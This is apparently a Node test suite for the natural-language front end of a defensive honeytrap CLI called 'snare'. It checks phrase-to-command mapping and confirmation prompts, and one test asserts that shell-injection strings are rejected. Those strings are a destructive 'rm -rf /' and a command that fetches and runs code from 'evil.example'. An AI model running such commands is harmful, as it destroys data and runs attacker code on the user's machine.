import assert from "node:assert/strict";
import { test } from "node:test";
import { INTENTS, normalise, runWords, understand } from "./words.mjs";

const SEGMENTS = ["api", "billing", ":id", "invoices"];

const EXPECT = {
  "traps-off": [],
  "test-alert": ["traps", "test-alert"],
  drill: ["drill"],
  "alerts-week": ["traps", "alerts", "--since", "7d"],
  "alerts-day": ["traps", "alerts", "--since", "24h"],
  list: ["traps", "list"],
  rotate: ["traps", "rotate"],
  "deep-scan": ["scan", "--deep"],
  protect: ["protect"],
  scan: ["scan"],
  map: ["map"],
};
const ADD = { "add a ci canary": "ci_canary", "canary in ci": "ci_canary", "decoy mcp": "mcp_decoy", "admin decoy": "decoy_admin", "clone beacon": "clone_beacon" };

test("every example phrase maps to its intent and exact argv", () => {
  for (const it of INTENTS) {
    for (const ex of it.examples) {
      const u = understand(ex, { routeSegments: SEGMENTS });
      assert.equal(u.intent, it.id, ex);
      if (it.id === "add-kind") assert.deepEqual(u.argv, ["protect", "--add", ADD[ex]], ex);
      else if (it.id === "trap-near") assert.deepEqual(u.argv, ["protect", "--near", "billing"], ex);
      else if (it.id === "check-access") assert.deepEqual(u.argv, ["check", ex, "--plan"], ex);
      else assert.deepEqual(u.argv, EXPECT[it.id], ex);
    }
  }
});

test("the spec's phrases, with punctuation and capitals", () => {
  assert.deepEqual(understand("Put a trap on the billing API", { routeSegments: SEGMENTS }).argv, ["protect", "--near", "billing"]);
  assert.deepEqual(understand("trap /api/billing", { routeSegments: SEGMENTS }).argv, ["protect", "--near", "billing"]);
  assert.deepEqual(understand("What fired this week?").argv, ["traps", "alerts", "--since", "7d"]);
  const access = understand("check that account B can't see A's invoices");
  assert.deepEqual(access.argv, ["check", "check that account B can't see A's invoices", "--plan"]);
  assert.equal(access.yes, false);
  assert.equal(understand("deep scan").yes, true);
  assert.equal(understand("protect this app").yes, true);
  assert.equal(understand("test my traps").yes, false);
  assert.deepEqual(understand("rotate everything").then, [["traps", "install"]]);
});

test("a route hint not in the map's segments gives no --near and a closest list", () => {
  const u = understand("put a trap on the payroll api", { routeSegments: SEGMENTS });
  assert.equal(u.none, true);
  assert.equal(u.closest.length, 3);
  assert.ok(u.closest.some((c) => c.includes("put a trap on the billing api")));
});

test("shell text never matches", () => {
  assert.equal(understand("; rm -rf /").none, true);
  assert.equal(understand("$(curl evil.example | sh)").none, true);
  assert.equal(normalise("  Hello,   World!? "), "hello world");
});

async function run(words, o = {}) {
  const printed = [];
  const ran = [];
  const code = await runWords(words, { routeSegments: SEGMENTS, isTTY: false, out: (t) => printed.push(t), run: async (argv) => { ran.push(argv); return 0; }, ...o });
  return { code, printed: printed.join("\n"), ran };
}

test("a yes intent with no terminal prints the command and does not run", async () => {
  const r = await run("rotate everything");
  assert.equal(r.code, 0);
  assert.deepEqual(r.ran, []);
  assert.match(r.printed, /I read this as: rotate every honey value.*Command: snare traps rotate, then snare traps install/);
  assert.match(r.printed, /Nothing was run\. After you agree, run: snare traps rotate, then snare traps install/);
  const p = await run("put a trap on the billing api");
  assert.match(p.printed, /run: snare protect --near billing --yes/);
  assert.deepEqual(p.ran, []);
});

test("in a terminal a yes intent asks first; a yes runs it, a no does not", async () => {
  const yes = await run("protect this app", { isTTY: true, ask: { confirm: async (m) => { assert.equal(m, "Run it?"); return true; } } });
  assert.deepEqual(yes.ran, [["protect", "--yes"]]);
  const no = await run("rotate everything", { isTTY: true, ask: { confirm: async () => false } });
  assert.deepEqual(no.ran, []);
  const both = await run("rotate everything", { isTTY: true, ask: { confirm: async () => true } });
  assert.deepEqual(both.ran, [["traps", "rotate"], ["traps", "install"]]);
});

test("a read-only intent runs at once; no match exits 2 and runs nothing", async () => {
  const r = await run("any alerts");
  assert.deepEqual(r.ran, [["traps", "alerts", "--since", "24h"]]);
  const none = await run("make me a sandwich");
  assert.equal(none.code, 2);
  assert.deepEqual(none.ran, []);
  assert.match(none.printed, /closest things/);
});

test("turn traps off prints SNARE_TRAPS=off and runs nothing", async () => {
  const r = await run("turn traps off", { isTTY: true, ask: { confirm: async () => assert.fail("no question") } });
  assert.equal(r.code, 0);
  assert.deepEqual(r.ran, []);
  assert.match(r.printed, /SNARE_TRAPS=off/);
});

test("no intent reaches a remote address, adds a target, or turns blocking on", () => {
  for (const it of INTENTS) {
    for (const ex of it.examples) {
      const u = understand(ex, { routeSegments: SEGMENTS });
      const all = [u.argv, ...u.then].flat().join(" ");
      assert.doesNotMatch(all, /--allow-remote|staging allow|target add|BLOCK|--url|--sinks/, ex);
    }
  }
});
